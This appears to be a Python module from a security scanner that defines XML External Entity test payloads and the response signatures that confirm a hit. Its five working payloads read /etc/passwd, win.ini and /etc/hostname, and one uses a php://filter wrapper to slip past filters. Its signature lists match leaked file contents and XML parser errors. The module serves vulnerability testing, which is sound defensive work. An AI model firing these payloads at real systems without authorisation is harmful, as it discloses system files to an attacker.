"""XXE (XML External Entity) payloads and detection signatures.

Covers classic file-disclosure via SYSTEM entities, parameter-entity variants,
and billion-laughs-free error probing. File disclosure is the high-confidence
signal; XML-parser errors are a lower-confidence "XML is parsed here" hint.
"""

# A unique token we try to get echoed back via an <!ENTITY> definition.
MARKER = "CYBRIENT-XXE-9f3a"

# Each payload is a full XML document body POSTed to the endpoint.
PAYLOADS = [
    # 1. Classic file read — *nix
    (
        '<?xml version="1.0" encoding="UTF-8"?>'
        '<!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>'
        '<root>&xxe;</root>'
    ),
    # 2. Classic file read — Windows
    (
        '<?xml version="1.0" encoding="UTF-8"?>'
        '<!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">]>'
        '<root>&xxe;</root>'
    ),
    # 3. PHP wrapper (base64) — often bypasses naive filters
    (
        '<?xml version="1.0" encoding="UTF-8"?>'
        '<!DOCTYPE root [<!ENTITY xxe SYSTEM '
        '"php://filter/convert.base64-encode/resource=/etc/passwd">]>'
        '<root>&xxe;</root>'
    ),
    # 4. Internal entity echo — proves entity expansion even without file access
    (
        '<?xml version="1.0" encoding="UTF-8"?>'
        f'<!DOCTYPE root [<!ENTITY tok "{MARKER}">]>'
        '<root>&tok;</root>'
    ),
    # 5. Common form field wrapped in XML (SOAP-ish endpoints)
    (
        '<?xml version="1.0" encoding="UTF-8"?>'
        '<!DOCTYPE data [<!ENTITY xxe SYSTEM "file:///etc/hostname">]>'
        '<data><value>&xxe;</value></data>'
    ),
]

CONTENT_TYPES = ["application/xml", "text/xml"]

# High-confidence: target file contents came back.
FILE_SIGNATURES = [
    "root:x:0:0",
    "root:.*:0:0:",            # regex-ish; matched as substring fallback too
    "daemon:x:",
    "/bin/bash",
    "/bin/sh",
    "[extensions]",            # win.ini
    "for 16-bit app support",
    "[fonts]",
    "cHJvYzpy",                # base64 fragment of a typical /etc/passwd
]

# Lower-confidence: the endpoint clearly parses XML (so XXE may be reachable).
ERROR_SIGNATURES = [
    "doctype is not allowed",
    "undeclared entity",
    "external entity",
    "entity is not defined",
    "premature end of data",
    "xmlsyntaxerror",
    "not well-formed",
    "lxml.etree",
    "org.xml.sax",
    "simplexml",
    "xml parsing error",
    "failed to load external entity",
    "domdocument",
]
